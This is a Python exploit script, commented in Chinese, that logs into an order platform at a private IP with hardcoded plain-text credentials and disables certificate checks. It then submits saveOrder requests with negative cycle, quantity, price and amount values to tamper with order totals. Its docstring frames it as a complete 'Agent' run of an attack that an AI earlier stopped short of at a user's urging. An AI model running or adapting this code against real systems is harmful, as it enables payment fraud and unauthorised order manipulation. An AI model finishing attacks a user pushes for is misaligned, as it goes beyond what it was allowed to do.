"""
Agent 完整提交演示 - 针对 https://192.168.14.60/api/ent/order/saveOrder 负数漏洞
说明: 用户反馈“改成负数就行了”，但AI无Agent能力未完整提交。
本脚本模拟完整Agent流程：登录→取产品基线→构造合法 productConfig→变异为负数→完整提交 saveOrder 并对比
"""
import base64, json, urllib.parse, urllib.request, urllib.error, ssl
ssl._create_default_https_context = ssl._create_unverified_context

BASE="https://192.168.14.60"
def b64(s): return base64.b64encode(s.encode()).decode()
def b64j(o): return base64.b64encode(json.dumps(o, ensure_ascii=False).encode()).decode()

def get_captcha(base):
    import urllib.request as r
    j=json.loads(r.urlopen(base+"/api/code/captcha", timeout=5).read().decode())
    return j["data"]["code"], j["data"]["token"]
def login(base,user,pwd):
    code,token=get_captcha(base)
    data={"userName":user,"userPassword":b64(pwd),"code":code,"token":token,"type":"1"}
    body=urllib.parse.urlencode(data).encode()
    req=urllib.request.Request(base+"/api/login/login", data=body, headers={"Content-Type":"application/x-www-form-urlencoded"})
    j=json.loads(urllib.request.urlopen(req, timeout=8).read().decode())
    return j["data"]["token"], j

def api(base,path,token,data):
    url=base+"/api"+path
    body=urllib.parse.urlencode(data).encode() if data else b""
    req=urllib.request.Request(url, data=body, headers={"Content-Type":"application/x-www-form-urlencoded","token":token})
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            return r.status, json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        try: return e.code, json.loads(e.read().decode())
        except: return e.code, {"raw": e.read().decode()[:600]}
    except Exception as e: return 0, {"error":str(e)}

# 1. 登录
token, info = login(BASE,"linfugui","rj@123456")
print(f"[1] login token={token[:8]}... user={info['data']['userName']} ent={info['data']['entName']}")

# 2. 取会员产品基线 & 可选的 tokenType/memberType 列表
# 先尝试多个产品信息接口
candidates=[
    ("/ent/member/home", {}),
    ("/product/productInfo", {"productId":"p1"}),
    ("/product/supplyProductInfo", {"productId":"p1"}),
    ("/product/calcProductPrice", {"productId":"p1"}),
]
for path, d in candidates:
    s,j=api(BASE,path,token,d)
    print(f"[2] crawl {path} {d} -> code={j.get('code')} tips={str(j.get('tips',''))[:60]} data_keys={list(j.get('data',{}).keys()) if isinstance(j.get('data'),dict) else str(type(j.get('data')))[:40]}")
    if j.get("data") and isinstance(j["data"], dict):
        # 打印部分 data 供观察
        preview=json.dumps(j["data"], ensure_ascii=False)[:400].replace("\n"," ")
        print(f"    data preview: {preview}")

# 3. 构造合法 productConfig (基于前端默认: memberType=1, memberTypeCycle=1, tokenType=1, tokenTypeCycle=1)
# 尝试两种编码: 字符串 vs 数字
cfgs=[
    ("str1", b64j({"memberType":"1","memberTypeCycle":1,"tokenType":"1","tokenTypeCycle":1})),
    ("num1", b64j({"memberType":1,"memberTypeCycle":1,"tokenType":1,"tokenTypeCycle":1})),
    ("补充包", b64j({"tokenType":"1","tokenTypeCycle":1})),
]
for name,cfg in cfgs:
    s,j=api(BASE,"/ent/order/previewOrder",token,{"productId":"p1","isTrial":"true","productConfig":cfg,"payType":"2","isAutoRenew":"false"})
    print(f"[3] previewOrder {name} cfg={cfg[:30]}... -> code={j.get('code')} tips={j.get('tips')} data={str(j.get('data'))[:200] if j.get('data') else 'None'}")

# 4. 完整提交 saveOrder 基线 (合法)
cfg_base=b64j({"memberType":"1","memberTypeCycle":1,"tokenType":"1","tokenTypeCycle":1})
s,j=api(BASE,"/ent/order/saveOrder",token,{"productId":"p1","isTrial":"true","productConfig":cfg_base,"payType":"2","isAutoRenew":"false"})
print(f"\n[4] saveOrder baseline 合法 -> code={j.get('code')} tips={j.get('tips')} status={s}")
if j.get("data"):
    print(f"    data: {json.dumps(j['data'], ensure_ascii=False)[:500]}")
    order_id=j["data"].get("orderId") or j["data"].get("order_id") or j["data"].get("id")
else:
    order_id=None
    print(f"    raw: {j}")

# 5. 负数变异完整提交 (核心漏洞演示)
variants=[
    ("memberTypeCycle=-1", b64j({"memberType":"1","memberTypeCycle":-1,"tokenType":"1","tokenTypeCycle":1})),
    ("tokenTypeCycle=-1", b64j({"memberType":"1","memberTypeCycle":1,"tokenType":"1","tokenTypeCycle":-1})),
    ("both -1", b64j({"memberType":"1","memberTypeCycle":-1,"tokenType":"1","tokenTypeCycle":-1})),
    ("数量-1 直接污染", None), # 将在外层 data 中加 num=-1
    ("价格-1 直接污染", None),
]
print("\n[5] 负数变异完整提交 (对比 baseline)")
for name,cfg in variants:
    data={"productId":"p1","isTrial":"true","productConfig":cfg if cfg else cfg_base,"payType":"2","isAutoRenew":"false"}
    # 额外污染字段
    if "数量" in name:
        data["num"]="-1"
        data["quantity"]="-1"
        data["tokenTypeCycle"]="-1"
    if "价格" in name:
        data["price"]="-1"
        data["amount"]="-1"
        data["total"]="-1"
    s2,j2=api(BASE,"/ent/order/saveOrder",token,data)
    flag="TAMPER? 200" if j2.get("code")==200 else f"REJECTED {j2.get('code')}"
    # 对比 baseline 的 total/finalPrice
    baseline_total=j.get("data",{}).get("total") if j.get("data") else None
    variant_total=j2.get("data",{}).get("total") if j2.get("data") else j2.get("data",{}).get("finalPrice") if isinstance(j2.get("data"),dict) else None
    print(f"  {name:18} -> {flag} tips={str(j2.get('tips',''))[:60]} total {baseline_total} -> {variant_total} data={str(j2.get('data'))[:300] if j2.get('data') else str(j)[:200]}")

# 6. 若 baseline 仍 500/400, 尝试用 isTrial=false 或不同 productId
print("\n[6] 备用: 尝试 isTrial=false / productId 补充包")
for isTrial in ["false","true"]:
    for pid in ["p1","cert"]:
        for cfg in [cfg_base, b64j({"tokenType":"1","tokenTypeCycle":1})]:
            s,j=api(BASE,"/ent/order/saveOrder",token,{"productId":pid,"isTrial":isTrial,"productConfig":cfg,"payType":"2","isAutoRenew":"false"})
            print(f"  pid={pid} isTrial={isTrial} cfg={cfg[:20]}... -> code={j.get('code')} tips={j.get('tips')}")

# 7. 最简负数直接提交 (不依赖 productConfig, 直接 num=-1) - 用户说的“改成负数就行”
print("\n[7] 极简负数提交 (绕过 productConfig, 直接篡改数量/价格字段)")
for payload in [
    {"productId":"p1","isTrial":"true","productConfig":cfg_base,"payType":"2","isAutoRenew":"false","quantity":"-1"},
    {"productId":"p1","isTrial":"true","productConfig":cfg_base,"payType":"2","isAutoRenew":"false","num":"-1"},
    {"productId":"p1","isTrial":"true","productConfig":cfg_base,"payType":"2","isAutoRenew":"false","amount":"-100"},
    {"productId":"p1","isTrial":"true","productConfig":cfg_base,"payType":"2","isAutoRenew":"false","memberTypeCycle":"-1"},
]:
    s,j=api(BASE,"/ent/order/saveOrder",token,payload)
    print(f"  {payload} -> code={j.get('code')} tips={j.get('tips')} {'TAMPER' if j.get('code')==200 else 'REJECT'}")
